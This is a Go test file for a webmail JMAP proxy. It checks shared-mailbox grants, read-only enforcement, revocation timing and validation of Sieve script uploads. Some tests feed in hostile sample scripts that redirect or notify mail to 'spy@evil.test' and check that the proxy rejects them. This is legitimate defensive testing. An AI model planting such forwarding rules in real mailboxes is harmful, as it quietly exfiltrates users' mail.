package httpapi_test

import (
	"net/http"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	corev1 "github.com/meghrazchi/concord/gen/concord/core/v1"
)

// The fake Stalwart lists acc-shared (shared@example.test) in every session;
// the core decides whether the mailbox may open it.

func sharedGrant(write bool) *corev1.SharedMailboxAccess {
	return &corev1.SharedMailboxAccess{Address: "shared@example.test", Write: write}
}

func emailSet(accountID string) string {
	return `{"using":["urn:ietf:params:jmap:mail"],"methodCalls":[["Email/set",{"accountId":"` + accountID + `","update":{"e":{"keywords/$seen":true}}},"c1"]]}`
}

func TestWebmailOpensASharedAccountTheCoreGranted(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	env.core.grant("ana@acme.test", sharedGrant(false))

	session := env.do(t, webmailRequest{method: "GET", path: "/jmap/session"})
	require.Equal(t, http.StatusOK, session.Code, session.Body.String())
	assert.Contains(t, session.Body.String(), "acc-shared")
	assert.Contains(t, session.Body.String(), `"isReadOnly":true`)

	read := env.do(t, webmailRequest{method: "POST", path: "/jmap/api", body: apiCall("acc-shared", "Email/query")})
	assert.Equal(t, http.StatusOK, read.Code, read.Body.String())
	blob := env.do(t, webmailRequest{method: "GET", path: "/jmap/download/acc-shared/blob_1/x"})
	assert.Equal(t, http.StatusOK, blob.Code, "a blob of a shared account can be downloaded")

	write := env.do(t, webmailRequest{method: "POST", path: "/jmap/api", body: emailSet("acc-shared")})
	require.Equal(t, http.StatusForbidden, write.Code, "a read-only grant never changes mail")
	assert.Equal(t, "UNAUTHORIZED_SCOPE", decode(t, write)["reason"])
	folders := env.do(t, webmailRequest{
		method: "POST", path: "/jmap/api",
		body: `{"using":["urn:ietf:params:jmap:mail"],"methodCalls":[["Mailbox/set",{"accountId":"acc-shared"},"c1"]]}`,
	})
	assert.Equal(t, http.StatusForbidden, folders.Code, "folders of a shared mailbox are its owner's")
}

func TestWebmailWritesToASharedAccountOnlyWithAWriteGrant(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	env.core.grant("ana@acme.test", sharedGrant(true))
	write := env.do(t, webmailRequest{method: "POST", path: "/jmap/api", body: emailSet("acc-shared")})
	assert.Equal(t, http.StatusOK, write.Code, write.Body.String())
	session := env.do(t, webmailRequest{method: "GET", path: "/jmap/session"})
	assert.NotContains(t, session.Body.String(), `"isReadOnly":true`)
}

func TestWebmailRefusesASharedAccountTheCoreDidNotGrant(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	// bob is granted the shared mailbox, ana is not.
	env.core.grant("bob@acme.test", sharedGrant(true))

	session := env.do(t, webmailRequest{method: "GET", path: "/jmap/session"})
	assert.NotContains(t, session.Body.String(), "acc-shared")
	for _, spec := range []webmailRequest{
		{method: "POST", path: "/jmap/api", body: apiCall("acc-shared", "Email/get")},
		{method: "GET", path: "/jmap/download/acc-shared/blob_1/x"},
	} {
		assert.Equal(t, http.StatusForbidden, env.do(t, spec).Code, spec.path)
	}
	_, posted, _ := env.stalwart.snapshot()
	assert.Empty(t, posted)
}

func TestWebmailRevokedGrantEndsWithinTheSignInCacheWindow(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	env.core.grant("ana@acme.test", sharedGrant(true))
	read := webmailRequest{method: "POST", path: "/jmap/api", body: apiCall("acc-shared", "Email/get")}
	require.Equal(t, http.StatusOK, env.do(t, read).Code)

	env.core.grant("ana@acme.test") // revoked in the core
	assert.Equal(t, http.StatusOK, env.do(t, read).Code, "the cached sign-in is still honored inside the window")

	env.clock.advance(31)
	assert.Equal(t, http.StatusForbidden, env.do(t, read).Code, "the next sign-in sees the revocation")
	assert.NotContains(t, env.do(t, webmailRequest{method: "GET", path: "/jmap/session"}).Body.String(), "acc-shared")
}

func sieveSet(arguments string) string {
	return `{"using":["urn:ietf:params:jmap:core","urn:ietf:params:jmap:sieve"],"methodCalls":[["SieveScript/set",{"accountId":"acc-ana",` + arguments + `},"c1"]]}`
}

func sieveUpload(t *testing.T, env *webmailEnv, script string) (code int, blobID string) {
	t.Helper()
	w := env.do(t, webmailRequest{method: "POST", path: "/jmap/upload/acc-ana", body: script, header: map[string]string{"Content-Type": "application/sieve"}})
	if w.Code == http.StatusCreated {
		fields := decode(t, w)
		blobID, _ = fields["blobId"].(string)
	}
	return w.Code, blobID
}

func TestWebmailSieveUploadAndActivation(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	code, blobID := sieveUpload(t, env, `require ["fileinto"]; if header :contains "subject" "invoice" { fileinto "Invoices"; }`)
	require.Equal(t, http.StatusCreated, code)
	require.NotEmpty(t, blobID)

	set := env.do(t, webmailRequest{method: "POST", path: "/jmap/api", body: sieveSet(`"create":{"s":{"name":"filing","blobId":"` + blobID + `"}}`)})
	require.Equal(t, http.StatusOK, set.Code, set.Body.String())
	_, posted, _ := env.stalwart.snapshot()
	assert.Contains(t, string(posted[len(posted)-1]), blobID)
}

func TestWebmailSieveRefusesScriptsThatSendOrRunCode(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	for name, script := range map[string]string{
		"redirect": `redirect "spy@evil.test";`,
		"notify":   `require ["enotify"]; notify "mailto:spy@evil.test";`,
		"include":  `include "global";`,
		"text":     "vacation text:\nhi\n.\n;",
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			code, _ := sieveUpload(t, env, script)
			assert.Equal(t, http.StatusBadRequest, code)
		})
	}
	t.Cleanup(func() { assert.Zero(t, env.stalwart.uploadCount(), "a refused script never reaches Stalwart") })
}

func TestWebmailSieveChecksTheBlobAgainBeforeActivating(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	// A blob that did not come through the proxy's upload.
	env.stalwart.putBlob("sneaky", `redirect "spy@evil.test";`)
	set := env.do(t, webmailRequest{method: "POST", path: "/jmap/api", body: sieveSet(`"create":{"s":{"name":"x","blobId":"sneaky"}}`)})
	require.Equal(t, http.StatusBadRequest, set.Code, set.Body.String())
	assert.Equal(t, "INVALID_ARGUMENT", decode(t, set)["reason"])

	missing := env.do(t, webmailRequest{method: "POST", path: "/jmap/api", body: sieveSet(`"update":{"s":{"blobId":"missing1"}}`)})
	assert.Equal(t, http.StatusBadRequest, missing.Code, "a blob Stalwart does not have is refused")

	_, posted, _ := env.stalwart.snapshot()
	assert.Empty(t, posted, "nothing was forwarded")
}

func TestWebmailSieveKeepsAtMostTenScripts(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	_, blobID := sieveUpload(t, env, `keep;`)
	create := webmailRequest{method: "POST", path: "/jmap/api", body: sieveSet(`"create":{"s":{"name":"x","blobId":"` + blobID + `"}}`)}

	env.stalwart.setSieveScripts(9)
	assert.Equal(t, http.StatusOK, env.do(t, create).Code, "the tenth script fits")
	env.stalwart.setSieveScripts(10)
	full := env.do(t, create)
	require.Equal(t, http.StatusTooManyRequests, full.Code, full.Body.String())
	assert.Equal(t, "QUOTA_EXCEEDED", decode(t, full)["reason"])
}

func TestWebmailUploadIsForSieveScriptsOfTheMailboxOnly(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	env.core.grant("ana@acme.test", sharedGrant(true))
	sieve := map[string]string{"Content-Type": "application/sieve"}
	tests := map[string]struct {
		spec webmailRequest
		code int
	}{
		"a shared account":    {webmailRequest{method: "POST", path: "/jmap/upload/acc-shared", body: "keep;", header: sieve}, http.StatusForbidden},
		"another mailbox":     {webmailRequest{method: "POST", path: "/jmap/upload/acc-bob", body: "keep;", header: sieve}, http.StatusForbidden},
		"not a sieve script":  {webmailRequest{method: "POST", path: "/jmap/upload/acc-ana", body: "keep;", header: map[string]string{"Content-Type": "application/pdf"}}, http.StatusUnsupportedMediaType},
		"too large":           {webmailRequest{method: "POST", path: "/jmap/upload/acc-ana", body: strings.Repeat(" ", 64<<10+1), header: sieve}, http.StatusRequestEntityTooLarge},
		"no sign-in":          {webmailRequest{method: "POST", path: "/jmap/upload/acc-ana", body: "keep;", header: sieve, noAuth: true}, http.StatusUnauthorized},
		"a script with a NUL": {webmailRequest{method: "POST", path: "/jmap/upload/acc-ana", body: "keep;\x00", header: sieve}, http.StatusBadRequest},
	}
	for name, tc := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, tc.code, env.do(t, tc.spec).Code)
		})
	}
	t.Cleanup(func() { assert.Zero(t, env.stalwart.uploadCount()) })
}

func TestWebmailSieveStalwartFailureIsBadGateway(t *testing.T) {
	t.Parallel()
	env := newWebmailEnv(t, nil)
	require.Equal(t, http.StatusOK, env.do(t, webmailRequest{method: "GET", path: "/jmap/session"}).Code)
	env.stalwart.setStatus(http.StatusInternalServerError)
	code, _ := sieveUpload(t, env, `keep;`)
	assert.Equal(t, http.StatusBadGateway, code)
	set := env.do(t, webmailRequest{method: "POST", path: "/jmap/api", body: sieveSet(`"create":{"s":{"blobId":"blob-1"}}`)})
	assert.Equal(t, http.StatusBadGateway, set.Code)
}
